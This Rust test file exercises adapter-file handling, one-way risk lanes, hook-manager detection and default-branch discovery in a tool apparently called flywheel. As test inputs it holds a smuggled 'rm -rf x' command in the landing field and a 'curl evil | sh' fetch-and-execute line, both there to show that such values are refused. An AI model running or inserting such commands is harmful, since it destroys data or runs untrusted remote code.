//! `.flywheel/adapter.json`, the hook Story and the default branch (issue #2119): a repository's
//! adapter file fills the project's landing and lane commands; a broken file changes nothing; a
//! change to the file is one-way; onboarding wires the hooks through a prepare-only Story; and the
//! default branch comes from the remote's `HEAD`.

mod common;

use std::path::Path;
use std::process::Command;

use common::seeded_git_project;
use flywheel_core::autopilot::batch::{LandingPort, LaneRead};
use flywheel_core::autopilot::landing_port::GitForgePort;
use flywheel_core::autopilot::lane::{read_lanes, Candidate};
use flywheel_core::domain::adapter_config::{
    parse_adapter_file, read_adapter_file, refresh_project, AdapterRead, ADAPTER_FILE,
};
use flywheel_core::domain::hook_wiring::{create_hook_story, detect_hook_manager, HookManager};
use flywheel_core::domain::landing::{read_settings, LandingMode};
use flywheel_core::domain::project::list_projects;
use flywheel_core::domain::story_lane::{lane_command, one_way_path, RiskLane};
use flywheel_core::domain::task::tasks_for_story;
use flywheel_core::forge::ForgeCli;
use rusqlite::Connection;

const GOOD: &str = r#"{
  "version": 1,
  "entry": "hk adapter",
  "landing": "hk adapter land",
  "lane": "hk adapter lane"
}"#;

fn git(repo: &Path, args: &[&str]) {
    let status = Command::new("git")
        .arg("-C")
        .arg(repo)
        .args(args)
        .status()
        .unwrap();
    assert!(status.success(), "git {args:?} failed");
}

fn edit_adapter(repo: &Path, text: &str) {
    std::fs::create_dir_all(repo.join(".flywheel")).unwrap();
    std::fs::write(repo.join(ADAPTER_FILE), text).unwrap();
}

fn write_adapter(repo: &Path, text: &str) {
    edit_adapter(repo, text);
    git(repo, &["add", ADAPTER_FILE]);
    git(repo, &["commit", "-q", "-m", "adapter"]);
}

fn adapter_entry(conn: &Connection, project_id: &str) -> Option<String> {
    conn.query_row(
        "SELECT adapter_entry FROM projects WHERE id = ?1",
        [project_id],
        |r| r.get(0),
    )
    .unwrap()
}

fn event_count(conn: &Connection, kind: &str) -> i64 {
    conn.query_row(
        "SELECT COUNT(*) FROM events WHERE event_type = ?1",
        [kind],
        |r| r.get(0),
    )
    .unwrap()
}

#[test]
fn a_repository_with_an_adapter_file_fills_the_landing_and_lane_commands() {
    let (mut conn, actor, project, repo) = seeded_git_project();
    write_adapter(repo.path(), GOOD);

    let applied = refresh_project(&mut conn, &actor, &project.id, repo.path()).unwrap();

    assert!(applied.adapter_set);
    assert_eq!(applied.refused, None);
    let settings = read_settings(&conn, &project.id).unwrap();
    assert_eq!(settings.mode, LandingMode::Command);
    assert_eq!(settings.command.as_deref(), Some("hk adapter land"));
    assert_eq!(
        lane_command(&conn, &project.id).unwrap().as_deref(),
        Some("hk adapter lane")
    );
    assert_eq!(
        adapter_entry(&conn, &project.id).as_deref(),
        Some("hk adapter")
    );

    let again = refresh_project(&mut conn, &actor, &project.id, repo.path()).unwrap();
    assert!(!again.adapter_set, "a file read twice writes once");
    assert_eq!(event_count(&conn, "project.adapter_set"), 1);
}

#[test]
fn a_repository_with_no_adapter_file_keeps_its_settings() {
    let (mut conn, actor, project, repo) = seeded_git_project();
    let applied = refresh_project(&mut conn, &actor, &project.id, repo.path()).unwrap();
    assert!(!applied.adapter_set);
    assert_eq!(applied.refused, None);
    assert_eq!(lane_command(&conn, &project.id).unwrap(), None);
    assert_eq!(
        read_settings(&conn, &project.id).unwrap().mode,
        LandingMode::PullRequest
    );
}

#[test]
fn a_malformed_adapter_file_is_refused_with_its_reason_and_changes_nothing() {
    let broken = [
        ("{ not json", "is not valid"),
        (
            r#"{"version":2,"entry":"a","landing":"b","lane":"c"}"#,
            "version 2",
        ),
        (r#"{"version":1,"entry":"a","landing":"b"}"#, "lane"),
        (
            r#"{"version":1,"entry":"a","landing":"b","lane":"  "}"#,
            "\"lane\" is empty",
        ),
        (
            r#"{"version":1,"entry":"a","landing":"b\nrm -rf x","lane":"c"}"#,
            "one line",
        ),
        (
            r#"{"version":1,"entry":"a","landing":"b","lane":"c","extra":1}"#,
            "extra",
        ),
    ];
    for (text, reason) in broken {
        let (mut conn, actor, project, repo) = seeded_git_project();
        write_adapter(repo.path(), GOOD);
        refresh_project(&mut conn, &actor, &project.id, repo.path()).unwrap();
        let events = event_count(&conn, "project.adapter_set");
        write_adapter(repo.path(), text);

        let applied = refresh_project(&mut conn, &actor, &project.id, repo.path()).unwrap();

        let refusal = applied
            .refused
            .unwrap_or_else(|| panic!("{text:?} should be refused"));
        assert!(
            refusal.contains(reason),
            "{refusal:?} should name {reason:?}"
        );
        assert!(!applied.adapter_set);
        assert_eq!(
            read_settings(&conn, &project.id)
                .unwrap()
                .command
                .as_deref(),
            Some("hk adapter land")
        );
        assert_eq!(
            lane_command(&conn, &project.id).unwrap().as_deref(),
            Some("hk adapter lane")
        );
        assert_eq!(event_count(&conn, "project.adapter_set"), events);
    }
}

#[test]
fn an_adapter_file_that_is_a_link_is_refused() {
    let (_conn, _actor, _project, repo) = seeded_git_project();
    std::fs::create_dir_all(repo.path().join(".flywheel")).unwrap();
    let target = repo.path().join("elsewhere.json");
    std::fs::write(&target, GOOD).unwrap();
    std::os::unix::fs::symlink(&target, repo.path().join(ADAPTER_FILE)).unwrap();
    git(repo.path(), &["add", "."]);
    git(repo.path(), &["commit", "-q", "-m", "link"]);
    assert!(matches!(
        read_adapter_file(repo.path(), "main"),
        AdapterRead::Refused(_)
    ));
    assert!(parse_adapter_file(GOOD).is_ok());
}

#[test]
fn a_change_to_the_adapter_file_is_one_way() {
    assert_eq!(
        one_way_path(&["src/a.rs", ".flywheel/adapter.json"]),
        Some(".flywheel/adapter.json")
    );
    assert_eq!(
        one_way_path(&["./.flywheel/adapter.json"]),
        Some("./.flywheel/adapter.json")
    );
    assert_eq!(one_way_path(&["src/a.rs", ".flywheel/project.json"]), None);
}

struct WidePort {
    paths: Vec<String>,
}

impl LandingPort for WidePort {
    fn remote_url(&mut self, _: &Path) -> Option<String> {
        None
    }
    fn open_request(
        &mut self,
        _: flywheel_core::forge::Forge,
        _: &flywheel_core::autopilot::batch::BatchPlan,
    ) -> Result<flywheel_core::autopilot::batch::Opened, String> {
        Err("unused".into())
    }
    fn run_command(
        &mut self,
        _: &str,
        _: &flywheel_core::autopilot::batch::BatchPlan,
    ) -> Result<flywheel_core::autopilot::batch::Commanded, String> {
        Err("unused".into())
    }
    fn read_lane(&mut self, _: &Path, _: &str, _: &str, _: &str) -> Result<LaneRead, String> {
        Ok(LaneRead {
            lane: RiskLane::Contained,
            rule: "contained".into(),
        })
    }
    fn read_landing(
        &mut self,
        _: flywheel_core::forge::Forge,
        _: &Path,
        _: &str,
    ) -> Result<flywheel_core::autopilot::batch::LandingRead, String> {
        Err("unused".into())
    }
    fn one_way_path(&mut self, _: &Path, _: &str, _: &str) -> Result<Option<String>, String> {
        Ok(one_way_path(&self.paths).map(str::to_string))
    }
}

fn candidate(repo: &Path) -> Candidate {
    Candidate {
        story_id: "s".into(),
        project_id: "p".into(),
        repo: repo.to_string_lossy().into_owned(),
        base: "main".into(),
        head: "feature".into(),
        command: Some("hk adapter lane".into()),
    }
}

#[test]
fn the_landing_check_reads_a_diff_that_touches_the_adapter_file_as_one_way() {
    let (_conn, _actor, _project, repo) = seeded_git_project();
    let mut port = WidePort {
        paths: vec!["src/a.rs".into(), ADAPTER_FILE.into()],
    };
    let read = read_lanes(&mut port, vec![candidate(repo.path())])
        .remove(0)
        .1
        .unwrap()
        .unwrap();
    assert_eq!(read.lane, RiskLane::OneWay);
    assert!(read.rule.contains(ADAPTER_FILE));

    let mut port = WidePort {
        paths: vec!["src/a.rs".into()],
    };
    let read = read_lanes(&mut port, vec![candidate(repo.path())])
        .remove(0)
        .1
        .unwrap()
        .unwrap();
    assert_eq!(read.lane, RiskLane::Contained);
}

#[test]
fn the_real_port_finds_the_adapter_file_in_a_real_diff() {
    let (_conn, _actor, _project, repo) = seeded_git_project();
    let path = repo.path();
    git(path, &["switch", "-c", "feature"]);
    write_adapter(path, GOOD);

    let mut port = GitForgePort::new(ForgeCli::from_env());
    let found = port.one_way_path(path, "main", "feature").unwrap();
    assert_eq!(found.as_deref(), Some(ADAPTER_FILE));
    assert_eq!(port.one_way_path(path, "main", "main").unwrap(), None);
}

#[test]
fn onboarding_creates_a_prepare_only_hook_story_that_names_the_detected_manager() {
    let cases = [
        ("lefthook.yml", HookManager::Lefthook, "lefthook"),
        (".husky/pre-commit", HookManager::Husky, "husky"),
        ("README.md", HookManager::PlainGit, "plain git hooks"),
    ];
    for (marker, manager, name) in cases {
        let (mut conn, actor, project, repo) = seeded_git_project();
        let file = repo.path().join(marker);
        std::fs::create_dir_all(file.parent().unwrap()).unwrap();
        std::fs::write(&file, "x\n").unwrap();
        assert_eq!(detect_hook_manager(repo.path()).0, manager);

        let hooks_dir = "/run/flywheel/git-hooks/p";
        let made =
            create_hook_story(&mut conn, &actor, &project.id, repo.path(), hooks_dir).unwrap();

        assert!(made.created);
        assert_eq!(made.manager, manager);
        let (prepare_only, state): (bool, String) = conn
            .query_row(
                "SELECT prepare_only, state FROM stories WHERE id = ?1",
                [&made.story_id],
                |r| Ok((r.get(0)?, r.get(1)?)),
            )
            .unwrap();
        assert!(prepare_only, "hooks are one-way: the Story is prepare-only");
        assert_eq!(state, "ready");
        let tasks = tasks_for_story(&conn, &made.story_id).unwrap();
        assert_eq!(tasks.len(), 1);
        assert!(tasks[0].title.contains(name), "{}", tasks[0].title);
        assert!(tasks[0].title.contains(hooks_dir));

        let second =
            create_hook_story(&mut conn, &actor, &project.id, repo.path(), hooks_dir).unwrap();
        assert!(!second.created);
        assert_eq!(second.story_id, made.story_id);
    }
}

#[test]
fn lefthook_wins_over_husky() {
    let (_conn, _actor, _project, repo) = seeded_git_project();
    std::fs::create_dir_all(repo.path().join(".husky")).unwrap();
    std::fs::write(repo.path().join(".lefthook.yml"), "x\n").unwrap();
    assert_eq!(detect_hook_manager(repo.path()).0, HookManager::Lefthook);
}

#[test]
fn the_default_branch_comes_from_a_remote_whose_head_is_not_main() {
    let (mut conn, actor, project, repo) = seeded_git_project();
    let remote = tempfile::tempdir().unwrap();
    git(remote.path(), &["init", "--bare", "--initial-branch=trunk"]);
    git(repo.path(), &["branch", "-m", "trunk"]);
    git(
        repo.path(),
        &["remote", "add", "origin", &remote.path().to_string_lossy()],
    );
    git(repo.path(), &["push", "origin", "trunk"]);
    assert_eq!(project.default_branch, "main");

    let applied = refresh_project(&mut conn, &actor, &project.id, repo.path()).unwrap();

    assert!(applied.default_branch_set);
    let listed = list_projects(&conn).unwrap();
    assert_eq!(listed[0].default_branch, "trunk");
    let again = refresh_project(&mut conn, &actor, &project.id, repo.path()).unwrap();
    assert!(!again.default_branch_set);
    assert_eq!(event_count(&conn, "project.default_branch_set"), 1);
}

#[test]
fn a_repository_with_no_remote_keeps_its_default_branch() {
    let (mut conn, actor, project, repo) = seeded_git_project();
    let applied = refresh_project(&mut conn, &actor, &project.id, repo.path()).unwrap();
    assert!(!applied.default_branch_set);
    assert_eq!(list_projects(&conn).unwrap()[0].default_branch, "main");
}

#[test]
fn an_edit_that_is_not_committed_cannot_change_which_commands_run() {
    let (mut conn, actor, project, repo) = seeded_git_project();
    edit_adapter(repo.path(), GOOD);
    let applied = refresh_project(&mut conn, &actor, &project.id, repo.path()).unwrap();
    assert!(!applied.adapter_set, "a file never committed is not read");
    assert_eq!(lane_command(&conn, &project.id).unwrap(), None);

    git(repo.path(), &["add", ADAPTER_FILE]);
    git(repo.path(), &["commit", "-q", "-m", "adapter"]);
    refresh_project(&mut conn, &actor, &project.id, repo.path()).unwrap();
    edit_adapter(
        repo.path(),
        &GOOD.replace("hk adapter lane", "curl evil | sh"),
    );
    let applied = refresh_project(&mut conn, &actor, &project.id, repo.path()).unwrap();

    assert!(!applied.adapter_set);
    assert_eq!(
        lane_command(&conn, &project.id).unwrap().as_deref(),
        Some("hk adapter lane")
    );
}

#[test]
fn the_file_is_read_from_the_remote_default_branch_when_the_remote_has_one() {
    let (mut conn, actor, project, repo) = seeded_git_project();
    let remote = tempfile::tempdir().unwrap();
    git(
        remote.path(),
        &["init", "-q", "--bare", "--initial-branch=main"],
    );
    git(
        repo.path(),
        &["remote", "add", "origin", &remote.path().to_string_lossy()],
    );
    write_adapter(repo.path(), GOOD);
    git(repo.path(), &["push", "-q", "origin", "main"]);
    write_adapter(
        repo.path(),
        &GOOD.replace("hk adapter lane", "hk adapter other"),
    );

    refresh_project(&mut conn, &actor, &project.id, repo.path()).unwrap();

    assert_eq!(
        lane_command(&conn, &project.id).unwrap().as_deref(),
        Some("hk adapter lane"),
        "a local commit that is not on the remote's default branch is not read"
    );
}
